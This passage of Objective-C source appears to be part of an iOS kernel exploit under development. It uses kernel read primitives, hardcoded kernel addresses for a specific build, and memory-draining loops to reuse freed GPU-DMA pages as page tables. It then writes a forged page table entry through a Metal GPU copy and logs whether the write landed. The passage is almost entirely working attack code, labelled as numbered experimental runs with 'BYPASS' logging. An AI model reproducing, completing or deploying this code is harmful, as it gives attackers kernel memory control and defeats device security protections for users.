                if ((w0 & 0xffULL) == 0xABULL && (w0 >> 8) == 0) {
                    munmap(va, pageSize);
                    if (attempts <= 4 || (attempts % 32) == 0) {
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS PTRETRY attempt=%d landedAs=data freed=1",
                            attempts]);
                    }
                    continue;
                }
                if ((widx & 3ULL) == 3ULL && widx != 0) {
                    landedPT = 1;
                    ptIndex = idx;
                    ptOrig = widx;
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS PTREUSE SUCCESS attempt=%d va=0x%llx idx=%llu pte=0x%llx [%s] pa=0x%llx",
                        attempts, (uint64_t)va, ptIndex, ptOrig,
                        PteFlagsString(ptOrig).UTF8String, gpu.pa]);
                    break;
                }
                if ((w0 & 3ULL) == 3ULL && w0 != 0) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS PTRETRY attempt=%d w0_pte=0x%llx idxpte=0x%llx",
                        attempts, w0, widx]);
                    break;
                }
                if (attempts <= 4 || (attempts % 32) == 0) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS PTRETRY attempt=%d w0=%016llx widx=%016llx",
                        attempts, w0, widx]);
                }
            }
        }

        if (landedPT) {
            uint8_t *craft = mmap(NULL, pageSize, PROT_READ | PROT_WRITE,
                                  MAP_PRIVATE | MAP_ANON, -1, 0);
            if (craft != MAP_FAILED) {
                memset(craft, 0, pageSize);
                uint64_t injected = ptOrig & ~kArmPteAF;
                *(uint64_t *)(craft + ptIndex * 8) = injected;
                memcpy(writer.contents, craft, pageSize);
                err = GPUCopy(queue, writer, 0, gpuBuf, 0, pageSize, NULL);
                uint64_t ptAfter = 0;
                KReadU64(gpu.alias + ptIndex * 8, &ptAfter);
                BypassLog([NSString stringWithFormat:
                    @"BYPASS PT_WRITE_TEST gpuErr=%@ orig=0x%llx injected=0x%llx after=0x%llx landed=%d",
                    err ?: @"none", ptOrig, injected, ptAfter,
                    ptAfter == injected ? 1 : 0]);
                if (ptAfter == injected) {
                    memset(craft, 0, pageSize);
                    *(uint64_t *)(craft + ptIndex * 8) = ptOrig;
                    memcpy(writer.contents, craft, pageSize);
                    NSString *rerr = GPUCopy(queue, writer, 0, gpuBuf, 0,
                                             pageSize, NULL);
                    uint64_t ptRestored = 0;
                    KReadU64(gpu.alias + ptIndex * 8, &ptRestored);
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS PT_WRITE_RESTORE gpuErr=%@ restored=%d",
                        rerr ?: @"none", ptRestored == ptOrig ? 1 : 0]);
                }
                munmap(craft, pageSize);
            }
        }
    } else if (gpu.found) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS STALE_REUSE gpu_reused_unsupported kind=%d", gpu.kind]);
    } else {
        BypassLog([NSString stringWithFormat:
            @"BYPASS STALE_REUSE NOT_REUSED chunks=%d ctrlFound=%d gpuAlias=0x%llx gpuStillCanary=%d",
            chunkCount, ctrl.found ? 1 : 0, gpu.alias,
            gpu.lastWord == gpu.canary ? 1 : 0]);
    }
}

// ---------------------------------------------------------------------------
// VM page array inspection + pinning/purgeable experiment (run 188).
// Static addresses (24A446):
//   vm_pages_first_pnum 0xfffffff007e08000 (u32)
//   vm_pages_end        0xfffffff007e08008 (ptr)
//   vm_pages            0xfffffff007e08010 (ptr)
//   vm_pages_count      0xfffffff007de1498 (u32)
// ---------------------------------------------------------------------------

typedef struct {
    BOOL valid;
    uint32_t firstPnum;
    uint32_t count;
    uint64_t pagesPtr;
    uint64_t pagesEnd;
} BypassVMGlobals;

static BypassVMGlobals gVM;

static BOOL BypassPAManaged(uint64_t pa) {
    if (!gVM.valid || !pa) return NO;
    uint32_t pnum = (uint32_t)(pa >> 14);
    if (pnum < gVM.firstPnum) return NO;
    return (uint64_t)(pnum - gVM.firstPnum) < (uint64_t)gVM.count;
}

static NSString *HexBytes(const uint8_t *bytes, size_t len) {
    NSMutableString *s = [NSMutableString stringWithCapacity:len * 2];
    for (size_t i = 0; i < len; ++i) [s appendFormat:@"%02x", bytes[i]];
    return s;
}

static BOOL ResolveVMGlobals(void) {
    memset(&gVM, 0, sizeof(gVM));
    const uint64_t kFirstPnum = 0xfffffff007e08000ULL;
    const uint64_t kPagesEnd  = 0xfffffff007e08008ULL;
    const uint64_t kPagesPtr  = 0xfffffff007e08010ULL;
    const uint64_t kCount     = 0xfffffff007de1498ULL;
    uint32_t first = 0, count = 0;
    uint64_t end = 0, pages = 0;
    BOOL ok1 = KReadBytes(kFirstPnum + gSlide, &first, 4);
    BOOL ok2 = KReadBytes(kCount + gSlide, &count, 4);
    BOOL ok3 = KReadU64(kPagesEnd + gSlide, &end);
    BOOL ok4 = KReadU64(kPagesPtr + gSlide, &pages);
    uint64_t span = (end > pages) ? (end - pages) : 0;
    gVM.firstPnum = first;
    gVM.count = count;
    gVM.pagesPtr = pages;
    gVM.pagesEnd = end;
    gVM.valid = ok1 && ok2 && ok3 && ok4 && pages && count >= 0x1000 &&
        count <= 0x8000000 && span >= (uint64_t)count * 0x40ULL &&
        span <= (uint64_t)count * 0x40ULL + 0x10000ULL;
    BypassLog([NSString stringWithFormat:
        @"BYPASS VMGLOB first=0x%x count=%u pages=0x%llx end=0x%llx span=0x%llx ok=%d",
        first, count, pages, end, span, gVM.valid ? 1 : 0]);
    return gVM.valid;
}

typedef struct {
    BOOL ok;
    uint64_t pageVA;
    uint32_t pnum;
    uint32_t index;
    uint8_t raw[0x40];
} BypassVMPage;

static uint64_t UnpackVMObject(uint32_t objp) {
    if (!objp) return 0;
    if (objp & 0x80000000u) {
        uint64_t idx = (uint64_t)(objp & 0x7fffffffu);
        if (gVM.valid && idx < (uint64_t)gVM.count) {
            return gVM.pagesPtr + idx * 0x40ULL;
        }
        return 0;
    }
    uint64_t v = ((uint64_t)objp << 6) + 0xffffffdc00000000ULL;
    if (v < 0xffffffdc00000000ULL) return 0;
    return v;
}

static BypassVMPage ReadVMPage(uint64_t pa) {
    BypassVMPage v;
    memset(&v, 0, sizeof(v));
    if (!gVM.valid || !pa) return v;
    uint32_t pnum = (uint32_t)(pa >> 14);
    if (pnum < gVM.firstPnum) return v;
    uint32_t idx = pnum - gVM.firstPnum;
    if (idx >= gVM.count) return v;
    v.pnum = pnum;
    v.index = idx;
    v.pageVA = gVM.pagesPtr + (uint64_t)idx * 0x40ULL;
    v.ok = KReadBytes(v.pageVA, v.raw, 0x40);
    return v;
}

static void LogVMPage(const char *tag, const char *name, uint64_t pa) {
    BypassVMPage v = ReadVMPage(pa);
    if (!v.ok) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS VMPAGE tag=%s name=%s pa=0x%llx read=FAIL", tag, name, pa]);
        return;
    }
    uint32_t objp = 0, busy = 0, pp = 0;
    uint64_t off = 0;
    uint16_t wire = 0;
    memcpy(&objp, v.raw + 0x1c, 4);
    memcpy(&off, v.raw + 0x20, 8);
    memcpy(&wire, v.raw + 0x28, 2);
    memcpy(&busy, v.raw + 0x2c, 4);
    memcpy(&pp, v.raw + 0x3c, 4);
    uint8_t qs = v.raw[0x2a];
    uint8_t fl = v.raw[0x2b];
    uint64_t obj = UnpackVMObject(objp);
    NSString *objs = @"";
    if (obj) {
        uint8_t ob[0x60];
        if (KReadBytes(obj, ob, sizeof(ob))) {
            objs = [NSString stringWithFormat:@" vmo=%@", HexBytes(ob, sizeof(ob))];
        } else {
            objs = @" vmo=READFAIL";
        }
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS VMPAGE tag=%s name=%s pa=0x%llx pnum=0x%x idx=%u qs=%u sp=%u lop=%u canon=%u wire=%u objp=0x%x obj=0x%llx off=0x%llx flags=0x%x busy=0x%x pp=%u%@",
        tag, name, pa, v.pnum, v.index, qs & 0x0f, (qs >> 4) & 0x03,
        (qs >> 6) & 1, (qs >> 7) & 1, wire, objp, obj, off, fl, busy, pp, objs]);
}

typedef struct {
    const char *name;
    uint8_t *base;
    uint32_t seed;
    uint64_t canary;
    BOOL havePT;
    uint64_t pa;
    uint64_t alias;
    BOOL found;
    int kind;
    int chunk;
    size_t page;
    uint8_t *va;
    uint64_t lastWord;
    int bufIdx;
} PinTrack;

static id<MTLBuffer> GetPinBuf(int idx, id<MTLBuffer> a, id<MTLBuffer> b, id<MTLBuffer> c) {
    if (idx == 0) return a;
    if (idx == 1) return b;
    if (idx == 2) return c;
    return nil;
}

static void RunReusedGPUTrack(id<MTLCommandQueue> queue, id<MTLBuffer> gpuBuf,
                              id<MTLBuffer> writer, PinTrack *gpu,
                              size_t pageSize) {
    BypassLog([NSString stringWithFormat:
        @"BYPASS STALE_HANDOFF name=%s kind=%d chunk=%d page=%zu va=%p",
        gpu->name, gpu->kind, gpu->chunk, gpu->page, gpu->va]);
    if (gpu->kind != 1 || !gpu->va) {
        BypassLog(@"BYPASS STALE_HANDOFF unsupported kind");
        return;
    }
    uint64_t *rq = (uint64_t *)gpu->va;
    for (size_t i = 0; i < pageSize / 8; ++i) {
        rq[i] = 0xCAFEBABE22220000ULL | (uint32_t)gpu->page;
    }
    NSString *err = GPUCopy(queue, writer, 0, gpuBuf, 0, pageSize, NULL);
    uint64_t newFirst = rq[0];
    uint64_t aliasWord = 0;
    KReadU64(gpu->alias, &aliasWord);
    BypassLog([NSString stringWithFormat:
        @"BYPASS STALE_DMA_WRITE gpuErr=%@ newVAFirst=0x%llx aliasWord=0x%llx expect=0x%llx landed=%d",
        err ?: @"none", newFirst, aliasWord, 0xFEEDFACE11110000ULL,
        newFirst == 0xFEEDFACE11110000ULL ? 1 : 0]);

    if (munmap(gpu->va, pageSize) != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS REFREE munmap failed errno=%d", errno]);
        return;
    }
    BypassLog([NSString stringWithFormat:@"BYPASS REFREE done va=%p", gpu->va]);

    const size_t sparseChunk = (size_t)1ULL << 30;
    const size_t sparseStep = (size_t)32ULL << 20;
    int landedPT = 0;
    uint64_t ptIndex = 0, ptOrig = 0;
    int attempts = 0;
    for (int sc = 0; sc < 7 && !landedPT; ++sc) {
        uint8_t *sr = mmap(NULL, sparseChunk, PROT_NONE,
                           MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
        if (sr == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS PTCHURN reserve stopped sc=%d errno=%d", sc, errno]);
            break;
        }
        for (size_t off = 0; off < sparseChunk && !landedPT; off += sparseStep) {
            uint8_t *va = sr + off;
            if (mprotect(va, pageSize, PROT_READ | PROT_WRITE) != 0) continue;
            *va = 0xAB;
            ++attempts;
            const uint64_t idx = ((uint64_t)va >> 14) & 0x7ffULL;
            uint64_t w0 = 0, widx = 0;
            KReadU64(gpu->alias, &w0);
            KReadU64(gpu->alias + idx * 8, &widx);
            if ((w0 & 0xffULL) == 0xABULL && (w0 >> 8) == 0) {
                munmap(va, pageSize);
                if (attempts <= 4 || (attempts % 32) == 0) {
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS PTRETRY attempt=%d landedAs=data freed=1", attempts]);
                }
                continue;
            }
            if ((widx & 3ULL) == 3ULL && widx != 0) {
                landedPT = 1;
                ptIndex = idx;
                ptOrig = widx;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS PTREUSE SUCCESS attempt=%d va=0x%llx idx=%llu pte=0x%llx [%s] pa=0x%llx",
                    attempts, (uint64_t)va, ptIndex, ptOrig,
                    PteFlagsString(ptOrig).UTF8String, gpu->pa]);
                break;
            }
            if ((w0 & 3ULL) == 3ULL && w0 != 0) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS PTRETRY attempt=%d w0_pte=0x%llx idxpte=0x%llx",
                    attempts, w0, widx]);
                break;
            }
            if (attempts <= 4 || (attempts % 32) == 0) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS PTRETRY attempt=%d w0=0x%llx widx=0x%llx",
                    attempts, w0, widx]);
            }
        }
    }
    if (!landedPT) {
        BypassLog(@"BYPASS PTCHURN no page-table landing");
        return;
    }
    uint8_t *craft = mmap(NULL, pageSize, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANON, -1, 0);
    if (craft == MAP_FAILED) {
        BypassLog(@"BYPASS PTCRAFT mmap failed");
        return;
    }
    memset(craft, 0, pageSize);
    uint64_t injected = ptOrig & ~kArmPteAF;
    *(uint64_t *)(craft + ptIndex * 8) = injected;
    memcpy(writer.contents, craft, pageSize);
    err = GPUCopy(queue, writer, 0, gpuBuf, 0, pageSize, NULL);
    uint64_t ptAfter = 0;
    KReadU64(gpu->alias + ptIndex * 8, &ptAfter);
    BypassLog([NSString stringWithFormat:
        @"BYPASS PT_WRITE_TEST gpuErr=%@ orig=0x%llx injected=0x%llx after=0x%llx landed=%d",
        err ?: @"none", ptOrig, injected, ptAfter, ptAfter == injected ? 1 : 0]);
    if (ptAfter == injected) {
        memset(craft, 0, pageSize);
        *(uint64_t *)(craft + ptIndex * 8) = ptOrig;
        memcpy(writer.contents, craft, pageSize);
        NSString *rerr = GPUCopy(queue, writer, 0, gpuBuf, 0, pageSize, NULL);
        uint64_t ptRestored = 0;
        KReadU64(gpu->alias + ptIndex * 8, &ptRestored);
        BypassLog([NSString stringWithFormat:
            @"BYPASS PT_WRITE_RESTORE gpuErr=%@ restored=%d",
            rerr ?: @"none", ptRestored == ptOrig ? 1 : 0]);
    }
    munmap(craft, pageSize);
}

static void RunPinningExperiment(id<MTLDevice> device, id<MTLCommandQueue> queue) {
    const size_t pageSize = (size_t)vm_page_size;
    const size_t trackPages = 16;
    const size_t trackLen = trackPages * pageSize;
    BypassLog(@"BYPASS PIN BEGIN");
    LogVMStats("PIN_START");
    ResolveVMGlobals();

    PinTrack tr[4];
    memset(tr, 0, sizeof(tr));
    const char *names[4] = { "ctrl", "gpuA", "gpuB", "gpuC" };
    const uint32_t seeds[4] = { 9, 8, 7, 6 };
    const int bufIdx[4] = { -1, 0, 1, 2 };
    for (int i = 0; i < 4; ++i) {
        tr[i].name = names[i];
        tr[i].seed = seeds[i];
        tr[i].canary = RegionCanary((uint32_t)(0 ^ (seeds[i] << 16)));
        tr[i].bufIdx = bufIdx[i];
        tr[i].base = mmap(NULL, trackLen, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANON, -1, 0);
        if (tr[i].base == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS PIN mmap failed name=%s errno=%d", names[i], errno]);
            return;
        }
        FillRegionCanary(tr[i].base, trackLen, seeds[i]);
    }

    id<MTLBuffer> bufA = [device newBufferWithBytesNoCopy:tr[1].base
                                                   length:trackLen
                                                  options:MTLResourceStorageModeShared
                                              deallocator:nil];
    id<MTLBuffer> bufB = [device newBufferWithBytesNoCopy:tr[2].base
                                                   length:trackLen
                                                  options:MTLResourceStorageModeShared
                                              deallocator:nil];
    id<MTLBuffer> bufC = [device newBufferWithBytesNoCopy:tr[3].base
                                                   length:trackLen
                                                  options:MTLResourceStorageModeShared
                                              deallocator:nil];
    id<MTLBuffer> readback = [device newBufferWithLength:trackLen
                                                 options:MTLResourceStorageModeShared];
    id<MTLBuffer> writer = [device newBufferWithLength:pageSize
                                               options:MTLResourceStorageModeShared];
    if (!bufA || !bufB || !bufC || !readback || !writer) {
        BypassLog(@"BYPASS PIN buffer alloc failed");
        return;
    }
    uint64_t *wq = (uint64_t *)writer.contents;
    for (size_t i = 0; i < pageSize / 8; ++i) wq[i] = 0xFEEDFACE11110000ULL;

    LogVMStats("AFTER_WRAP");

    for (int i = 1; i < 4; ++i) {
        id<MTLBuffer> b = GetPinBuf(tr[i].bufIdx, bufA, bufB, bufC);
        NSString *err = GPUCopy(queue, b, 0, readback, 0, trackLen, NULL);
        uint64_t first = ((const uint64_t *)readback.contents)[0];
        BypassLog([NSString stringWithFormat:
            @"BYPASS PIN GPU_READ name=%s err=%@ first=0x%llx expect=0x%llx match=%d",
            tr[i].name, err ?: @"none", first, tr[i].canary,
            first == tr[i].canary ? 1 : 0]);
        err = GPUCopy(queue, writer, 0, b, 0, pageSize, NULL);
        uint64_t cpuFirst = ((const uint64_t *)tr[i].base)[0];
        BypassLog([NSString stringWithFormat:
            @"BYPASS PIN GPU_WRITE name=%s err=%@ cpuFirst=0x%llx expect=0x%llx match=%d",
            tr[i].name, err ?: @"none", cpuFirst, 0xFEEDFACE11110000ULL,
            cpuFirst == 0xFEEDFACE11110000ULL ? 1 : 0]);
    }
    for (int i = 0; i < 4; ++i) {
        FillRegionCanary(tr[i].base, trackLen, tr[i].seed);
    }

    for (int i = 0; i < 4; ++i) {
        BypassPteWalk w = WalkUserVA((uint64_t)tr[i].base);
        if (!w.ok) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS PIN PT name=%s walk=FAIL", tr[i].name]);
            continue;
        }
        tr[i].havePT = YES;
        tr[i].pa = w.pa;
        tr[i].alias = w.alias;
        BypassLog([NSString stringWithFormat:
            @"BYPASS PIN PT name=%s va=0x%llx leaf=0x%llx [%s] pa=0x%llx alias=0x%llx",
            tr[i].name, (uint64_t)tr[i].base, w.leaf,
            PteFlagsString(w.leaf).UTF8String, tr[i].pa, tr[i].alias]);
        LogVMPage("WRAP", tr[i].name, tr[i].pa);
    }

    int rcB = madvise(tr[2].base, trackLen, MADV_DONTNEED);
    int errB = errno;
    int rcC = madvise(tr[3].base, trackLen, MADV_FREE);
    int errC = errno;
    BypassLog([NSString stringWithFormat:
        @"BYPASS PIN MADV name=gpuB op=DONTNEED rc=%d errno=%d", rcB, errB]);
    BypassLog([NSString stringWithFormat:
        @"BYPASS PIN MADV name=gpuC op=FREE rc=%d errno=%d", rcC, errC]);
    for (int i = 0; i < 4; ++i) LogVMPage("AFTER_MADV", tr[i].name, tr[i].pa);

    for (int i = 0; i < 4; ++i) munmap(tr[i].base, trackLen);
    for (int i = 0; i < 4; ++i) {
        BypassPteWalk w = WalkUserVA((uint64_t)tr[i].base);
        BypassLog([NSString stringWithFormat:
            @"BYPASS PIN RELEASED name=%s pte=0x%llx", tr[i].name, w.entries[2]]);
        LogVMPage("AFTER_MUNMAP", tr[i].name, tr[i].pa);
    }
    LogVMStats("AFTER_MUNMAP");

    const size_t chunkSize = (size_t)64ULL << 20;
    const size_t chunkPages = chunkSize / pageSize;
    uint8_t *chunks[48] = {0};
    int chunkCount = 0;
    int ctrlChunk = -1;
    int gpuFound = -1;
    const int phase1Max = 28;

    for (int c = 0; c < phase1Max; ++c) {
        uint8_t *chunk = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
        if (chunk == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN mmap stopped chunk=%d errno=%d", c, errno]);
            break;
        }
        chunks[chunkCount++] = chunk;
        for (size_t p = 0; p < chunkPages; ++p) {
            uint64_t *pq = (uint64_t *)(chunk + p * pageSize);
            pq[0] = 0xD000000000000000ULL | ((uint64_t)c << 32) | (uint64_t)p;
        }
        for (int t = 0; t < 4; ++t) {
            if (!tr[t].havePT || tr[t].found) continue;
            KReadU64(tr[t].alias, &tr[t].lastWord);
            uint64_t w = tr[t].lastWord;
            if (w != tr[t].canary) {
                tr[t].found = YES;
                int kind = 3;
                if ((w & 0xffff000000000000ULL) == 0xD000000000000000ULL) {
                    kind = 1;
                    tr[t].chunk = (int)((w >> 32) & 0xffff);
                    tr[t].page = (size_t)(w & 0xffffffffULL);
                    if (tr[t].chunk >= 0 && tr[t].chunk < chunkCount &&
                        tr[t].page < chunkPages) {
                        tr[t].va = chunks[tr[t].chunk] + tr[t].page * pageSize;
                    }
                } else if ((w & 3ULL) == 3ULL) {
                    kind = 2;
                }
                tr[t].kind = kind;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS DRAIN_REUSED name=%s chunk=%d mb=%d kind=%d chunkIdx=%d page=%zu va=%p w=0x%llx",
                    tr[t].name, c, (c + 1) * 64, kind, tr[t].chunk, tr[t].page,
                    tr[t].va, w]);
                if (t == 0 && ctrlChunk < 0) ctrlChunk = c;
                if (t > 0 && gpuFound < 0) gpuFound = t;
            }
        }
        if ((c % 4) == 3 || gpuFound >= 0 || (ctrlChunk >= 0 && c == ctrlChunk + 2)) {
            vm_statistics64_data_t st;
            memset(&st, 0, sizeof(st));
            mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
            uint32_t freeCount = 0;
            if (host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                  (host_info64_t)&st, &cnt) == KERN_SUCCESS) {
                freeCount = st.free_count;
            }
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN chunk=%d mb=%d free=%u ctrl=0x%llx gpuA=0x%llx gpuB=0x%llx gpuC=0x%llx",
                c, (c + 1) * 64, freeCount, tr[0].lastWord, tr[1].lastWord,
                tr[2].lastWord, tr[3].lastWord]);
        }
        if (gpuFound >= 0) break;
        if (ctrlChunk >= 0 && c >= ctrlChunk + 2) break;
    }

    LogVMStats("AFTER_P1");
    BypassLog([NSString stringWithFormat:
        @"BYPASS DRAIN RESULT ctrl_found=%d ctrl_chunk=%d gpuA_found=%d gpuB_found=%d gpuC_found=%d chunks=%d gpuFound=%d",
        tr[0].found ? 1 : 0, tr[0].chunk, tr[1].found ? 1 : 0,
        tr[2].found ? 1 : 0, tr[3].found ? 1 : 0, chunkCount, gpuFound]);
    for (int i = 0; i < 4; ++i) LogVMPage("P1_END", tr[i].name, tr[i].pa);

    if (gpuFound >= 0) {
        id<MTLBuffer> gb = GetPinBuf(tr[gpuFound].bufIdx, bufA, bufB, bufC);
        RunReusedGPUTrack(queue, gb, writer, &tr[gpuFound], pageSize);
        BypassLog(@"BYPASS PIN DONE_AFTER_REUSE");
        return;
    }

    @try {
        if ([bufA respondsToSelector:@selector(setPurgeableState:)]) {
            MTLPurgeableState s1 = [bufA setPurgeableState:MTLPurgeableStateVolatile];
            BypassLog([NSString stringWithFormat:
                @"BYPASS PIN PURGE name=gpuA op=Volatile ret=%ld", (long)s1]);
            LogVMPage("PURGE_VOL", "gpuA", tr[1].pa);
            LogVMStats("PURGE_VOL");
            MTLPurgeableState s2 = [bufA setPurgeableState:MTLPurgeableStateEmpty];
            BypassLog([NSString stringWithFormat:
                @"BYPASS PIN PURGE name=gpuA op=Empty ret=%ld", (long)s2]);
            LogVMPage("PURGE_EMPTY", "gpuA", tr[1].pa);
            LogVMStats("PURGE_EMPTY");
            MTLPurgeableState s3 = [bufA setPurgeableState:MTLPurgeableStateNonVolatile];
            BypassLog([NSString stringWithFormat:
                @"BYPASS PIN PURGE name=gpuA op=NonVolatile ret=%ld", (long)s3]);
            LogVMPage("PURGE_NONVOL", "gpuA", tr[1].pa);
        } else {
            BypassLog(@"BYPASS PIN PURGE unsupported selector");
        }
    } @catch (NSException *ex) {
        BypassLog([NSString stringWithFormat:@"BYPASS PIN PURGE exception=%@", ex.reason]);
    }

    int phase2Limit = chunkCount + 6;
    if (phase2Limit > 34) phase2Limit = 34;
    for (int c = chunkCount; c < phase2Limit; ++c) {
        uint8_t *chunk = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
        if (chunk == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN2 mmap stopped chunk=%d errno=%d", c, errno]);
            break;
        }
        chunks[chunkCount++] = chunk;
        for (size_t p = 0; p < chunkPages; ++p) {
            uint64_t *pq = (uint64_t *)(chunk + p * pageSize);
            pq[0] = 0xD000000000000000ULL | ((uint64_t)c << 32) | (uint64_t)p;
        }
        for (int t = 1; t < 4; ++t) {
            if (!tr[t].havePT || tr[t].found) continue;
            uint64_t w = 0;
            KReadU64(tr[t].alias, &w);
            tr[t].lastWord = w;
            if (w != tr[t].canary) {
                tr[t].found = YES;
                int kind = 3;
                if ((w & 0xffff000000000000ULL) == 0xD000000000000000ULL) {
                    kind = 1;
                    tr[t].chunk = (int)((w >> 32) & 0xffff);
                    tr[t].page = (size_t)(w & 0xffffffffULL);
                    if (tr[t].chunk >= 0 && tr[t].chunk < chunkCount &&
                        tr[t].page < chunkPages) {
                        tr[t].va = chunks[tr[t].chunk] + tr[t].page * pageSize;
                    }
                } else if ((w & 3ULL) == 3ULL) {
                    kind = 2;
                }
                tr[t].kind = kind;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS DRAIN2_REUSED name=%s chunk=%d mb=%d kind=%d chunkIdx=%d page=%zu va=%p w=0x%llx",
                    tr[t].name, c, (c + 1) * 64, kind, tr[t].chunk, tr[t].page,
                    tr[t].va, w]);
                if (gpuFound < 0) gpuFound = t;
            }
        }
        if ((c % 2) == 1 || gpuFound >= 0) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN2 chunk=%d mb=%d gpuA=0x%llx gpuB=0x%llx gpuC=0x%llx",
                c, (c + 1) * 64, tr[1].lastWord, tr[2].lastWord, tr[3].lastWord]);
        }
        if (gpuFound >= 0) break;
    }
    if (gpuFound >= 0) {
        id<MTLBuffer> gb = GetPinBuf(tr[gpuFound].bufIdx, bufA, bufB, bufC);
        RunReusedGPUTrack(queue, gb, writer, &tr[gpuFound], pageSize);
        BypassLog(@"BYPASS PIN DONE_AFTER_PURGE");
        return;
    }

    BypassLog(@"BYPASS PIN RELEASE_BUF name=gpuB");
    bufB = nil;
    LogVMPage("AFTER_BUFB_NIL", "gpuB", tr[2].pa);
    LogVMStats("AFTER_BUFB_NIL");

    int phase3Limit = chunkCount + 6;
    if (phase3Limit > 40) phase3Limit = 40;
    for (int c = chunkCount; c < phase3Limit; ++c) {
        uint8_t *chunk = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
        if (chunk == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN3 mmap stopped chunk=%d errno=%d", c, errno]);
            break;
        }
        chunks[chunkCount++] = chunk;
        for (size_t p = 0; p < chunkPages; ++p) {
            uint64_t *pq = (uint64_t *)(chunk + p * pageSize);
            pq[0] = 0xD000000000000000ULL | ((uint64_t)c << 32) | (uint64_t)p;
        }
        for (int t = 1; t < 4; ++t) {
            if (!tr[t].havePT || tr[t].found) continue;
            uint64_t w = 0;
            KReadU64(tr[t].alias, &w);
            tr[t].lastWord = w;
            if (w != tr[t].canary) {
                tr[t].found = YES;
                int kind = 3;
                if ((w & 0xffff000000000000ULL) == 0xD000000000000000ULL) {
                    kind = 1;
                    tr[t].chunk = (int)((w >> 32) & 0xffff);
                    tr[t].page = (size_t)(w & 0xffffffffULL);
                    if (tr[t].chunk >= 0 && tr[t].chunk < chunkCount &&
                        tr[t].page < chunkPages) {
                        tr[t].va = chunks[tr[t].chunk] + tr[t].page * pageSize;
                    }
                } else if ((w & 3ULL) == 3ULL) {
                    kind = 2;
                }
                tr[t].kind = kind;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS DRAIN3_REUSED name=%s chunk=%d mb=%d kind=%d chunkIdx=%d page=%zu va=%p w=0x%llx",
                    tr[t].name, c, (c + 1) * 64, kind, tr[t].chunk, tr[t].page,
                    tr[t].va, w]);
                if (gpuFound < 0) gpuFound = t;
            }
        }
        if ((c % 2) == 1 || gpuFound >= 0) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS DRAIN3 chunk=%d mb=%d gpuA=0x%llx gpuB=0x%llx gpuC=0x%llx",
                c, (c + 1) * 64, tr[1].lastWord, tr[2].lastWord, tr[3].lastWord]);
        }
        if (gpuFound >= 0) break;
    }
    LogVMStats("AFTER_P3");
    for (int i = 1; i < 4; ++i) LogVMPage("P3_END", tr[i].name, tr[i].pa);
    BypassLog([NSString stringWithFormat:
        @"BYPASS PIN DONE_NOT_REUSED gpuA=%d gpuB=%d gpuC=%d chunks=%d",
        tr[1].found ? 1 : 0, tr[2].found ? 1 : 0, tr[3].found ? 1 : 0, chunkCount]);
}


// ---------------------------------------------------------------------------
// Run 189: GPU IOPL-wired page lifecycle (run 188 follow-up).
// Tracks explicit MTLBuffer lifetimes, deallocator firing, MADV_FREE /
// MADV_DONTNEED / munmap effects, and whether the GPU can still DMA to a
// page after XNU drops its UPL wiring (wire=0) while the buffer is alive.
// ---------------------------------------------------------------------------

static volatile int gUnwireDealloc[5];

static BOOL ReadObjCountsForPA(uint64_t pa, uint32_t *ref, uint32_t *res,
                               uint32_t *wired) {
    *ref = 0; *res = 0; *wired = 0;
    BypassVMPage v = ReadVMPage(pa);
    if (!v.ok) return NO;
    uint32_t objp = 0;
    memcpy(&objp, v.raw + 0x1c, 4);
    uint64_t obj = UnpackVMObject(objp);
    if (!obj) return NO;
    uint8_t b[0x38];
    if (!KReadBytes(obj, b, sizeof(b))) return NO;
    memcpy(ref, b + 0x28, 4);
    memcpy(res, b + 0x2c, 4);
    memcpy(wired, b + 0x30, 4);
    return YES;
}

static void LogUWirePage(const char *tag, const char *name, uint64_t pa) {
    BypassVMPage v = ReadVMPage(pa);
    if (!v.ok) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UW tag=%s name=%s pa=0x%llx read=FAIL", tag, name, pa]);
        return;
    }
    uint16_t wire = 0;
    memcpy(&wire, v.raw + 0x28, 2);
    uint8_t qs = v.raw[0x2a] & 0x0f;
    uint8_t fl = v.raw[0x2b];
    uint32_t ref = 0, res = 0, wired = 0;
    BOOL okc = ReadObjCountsForPA(pa, &ref, &res, &wired);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UW tag=%s name=%s pa=0x%llx qs=%u wire=%u fl=0x%x objref=%u res=%u objwired=%u ok=%d",
        tag, name, pa, qs, wire, fl, ref, res, wired, okc ? 1 : 0]);
}

static NSString *GPUCopyPooled(id<MTLCommandQueue> queue,
                               id<MTLBuffer> src, NSUInteger srcOffset,
